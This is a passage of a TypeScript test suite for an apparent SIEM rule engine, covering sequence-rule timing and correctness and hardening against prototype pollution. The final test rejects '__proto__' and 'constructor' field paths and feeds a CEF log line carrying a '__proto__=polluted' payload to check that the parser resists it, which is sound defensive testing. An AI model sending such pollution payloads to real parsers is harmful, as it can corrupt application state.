    // 2. 5,000 step-0 events followed by 5,000 step-1 events outside the 300s window
    // (defeats naive count-only fast-path skip; proves linear frontier matching is O(N))
    const outOfWindowEvents: NormalizedSiemEvent[] = [
      ...step0Only.slice(0, 5_000),
      ...Array.from({ length: 5_000 }, (_, i) => ({
        observed_at: new Date(baseMs + 600_000 + i * 10).toISOString(),
        source_type: 'waf_http' as const,
        source_name: 'acme-origin',
        category: 'http',
        action: 'request',
        outcome: 'failure' as const,
        severity: 'high' as const,
        host: 'api.northwind.example',
        src_ip: '203.0.113.50',
        http_method: 'GET',
        http_path: '/api/v1/orders',
        http_status: 500,
        tags: [],
        indicators: ['203.0.113.50'],
        mitre_techniques: [],
        attrs: {},
        raw_digest: (50_000 + i).toString(16).padStart(64, '0'),
      })),
    ];

    const t1 = performance.now();
    const outOfWindowMatches = evaluateSiemRules(outOfWindowEvents, compiled);
    const elapsedOut = performance.now() - t1;
    expect(outOfWindowMatches).toEqual([]);
    expect(elapsedOut).toBeLessThan(100);

    // 3. Correctness of multi-count sequence steps (min_count > 1) and non-reuse of single event
    const multiStepRule = compileSiemRule({
      rule_key: 'custom:multi_step_seq',
      title: 'Two probes then two errors',
      description: 'Requires two step-0 and two step-1 events within 60 seconds.',
      severity: 'high',
      enabled: true,
      builtin: false,
      mitre_techniques: ['T1190'],
      definition: {
        mode: 'sequence',
        group_by: ['src_ip'],
        window_seconds: 60,
        steps: [
          { where: [{ field: 'action', equals: 'probe' }], min_count: 2 },
          { where: [{ field: 'action', equals: 'error' }], min_count: 2 },
        ],
      },
    });
    const mkEv = (sec: number, action: string, idx: number): NormalizedSiemEvent => ({
      observed_at: new Date(baseMs + sec * 1000).toISOString(),
      source_type: 'waf_http',
      source_name: 'edge',
      category: 'http',
      action,
      outcome: 'logged',
      severity: 'medium',
      src_ip: '198.51.100.77',
      tags: [],
      indicators: [],
      mitre_techniques: [],
      attrs: {},
      raw_digest: idx.toString(16).padStart(64, 'a'),
    });
    const seqEvents = [
      mkEv(0, 'probe', 1),
      mkEv(10, 'probe', 2),
      mkEv(20, 'error', 3),
      mkEv(50, 'probe', 4),
      mkEv(55, 'probe', 5),
      mkEv(80, 'error', 6),
      mkEv(95, 'error', 7),
    ];
    const multiMatches = evaluateSiemRules(seqEvents, [multiStepRule]);
    expect(multiMatches).toHaveLength(1);
    expect(multiMatches[0]?.event_count).toBe(4);
    expect(multiMatches[0]?.first_seen_at).toBe(new Date(baseMs + 50_000).toISOString());
    expect(multiMatches[0]?.last_seen_at).toBe(new Date(baseMs + 95_000).toISOString());

    // Single overlapping event must not satisfy both steps simultaneously
    const overlapRule = compileSiemRule({
      rule_key: 'custom:overlap_seq',
      title: 'Overlap check',
      description: 'Two steps sharing predicate require two distinct events.',
      severity: 'medium',
      enabled: true,
      builtin: false,
      mitre_techniques: [],
      definition: {
        mode: 'sequence',
        group_by: ['src_ip'],
        window_seconds: 60,
        steps: [
          { where: [{ field: 'action', equals: 'probe' }], min_count: 1 },
          { where: [{ field: 'action', equals: 'probe' }], min_count: 1 },
        ],
      },
    });
    expect(evaluateSiemRules([mkEv(0, 'probe', 99)], [overlapRule])).toEqual([]);
    expect(
      evaluateSiemRules([mkEv(0, 'probe', 99), mkEv(5, 'probe', 100)], [overlapRule])
    ).toHaveLength(1);
  });

  it('hardens SIEM rules and CEF parser against prototype-chain traversal and pollution', () => {
    for (const badField of ['attrs.__proto__', 'attrs.constructor', 'attrs.prototype']) {
      expect(() =>
        compileSiemRule({
          rule_key: 'custom:bad_proto_where',
          title: 'Bad field',
          description: 'Must be rejected.',
          severity: 'low',
          enabled: true,
          builtin: false,
          mitre_techniques: [],
          definition: {
            mode: 'single',
            where: [{ field: badField, exists: true }],
          },
        })
      ).toThrow();

      expect(() =>
        compileSiemRule({
          rule_key: 'custom:bad_proto_group',
          title: 'Bad group_by',
          description: 'Must be rejected.',
          severity: 'low',
          enabled: true,
          builtin: false,
          mitre_techniques: [],
          definition: {
            mode: 'threshold',
            where: [{ field: 'action', equals: 'login' }],
            group_by: [badField],
            window_seconds: 60,
            threshold: 2,
          },
        })
      ).toThrow();
    }

    // Inherited Object.prototype keys like attrs.toString must NOT match via prototype lookup.
    const toStringRule = compileSiemRule({
      rule_key: 'custom:attrs_tostring',
      title: 'Check own attrs only',
      description: 'Must not resolve Object.prototype.toString.',
      severity: 'low',
      enabled: true,
      builtin: false,
      mitre_techniques: [],
      definition: {
        mode: 'single',
        where: [{ field: 'attrs.toString', exists: true }],
      },
    });
    const baseEvent: NormalizedSiemEvent = {
      observed_at: '2026-12-28T12:00:00.000Z',
      source_type: 'waf_http',
      source_name: 'edge',
      category: 'http',
      action: 'request',
      outcome: 'logged',
      severity: 'info',
      tags: [],
      indicators: [],
      mitre_techniques: [],
      attrs: {},
      raw_digest: 'b'.repeat(64),
    };
    expect(evaluateSiemRules([baseEvent], [toStringRule])).toEqual([]);

    // CEF extension parser uses null-prototype map and ignores prototype-chain keys safely.
    const cefLine =
      'CEF:0|Northwind|Edge|1.0|100|Test|5|__proto__=polluted constructor=bad prototype=bad toString=override src=198.51.100.10 act=blocked';
    const parsedCef = parseSiemLine(cefLine);
    expect(parsedCef.ok).toBe(true);
    expect(({} as Record<string, unknown>).polluted).toBeUndefined();
    if (parsedCef.ok) {
      expect(parsedCef.event.src_ip).toBe('198.51.100.10');
    }
  });
});
